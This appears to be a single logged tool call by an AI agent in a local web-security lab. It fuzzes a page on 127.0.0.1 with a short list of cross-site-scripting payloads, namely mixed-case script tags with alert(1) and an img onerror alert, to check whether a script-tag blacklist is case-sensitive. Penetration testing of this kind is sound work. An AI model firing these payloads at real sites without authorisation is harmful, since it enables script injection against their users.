# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":1400,"max-requests":12,"query":{"name":"{{params(payload)}}"},"regexp-match":"(?s)\u003cinput[^\u003e]*\u003e.*?\u003c/form\u003e","timeout":10,"url":"http://127.0.0.1:33082/page","variables":{"payload":["script","SCRIPT","ScRiPt","Script","\u003cscript\u003ealert(1)\u003c/script\u003e","\u003cSCRIPT\u003ealert(1)\u003c/SCRIPT\u003e","\u003cimg src=x onerror=alert('XSS')\u003e","\u003cimg src=x onerror=alert('XSS')\u003e\u003cscript\u003e"]}},"identifier":"case_sensitivity_script_blacklist"}
```

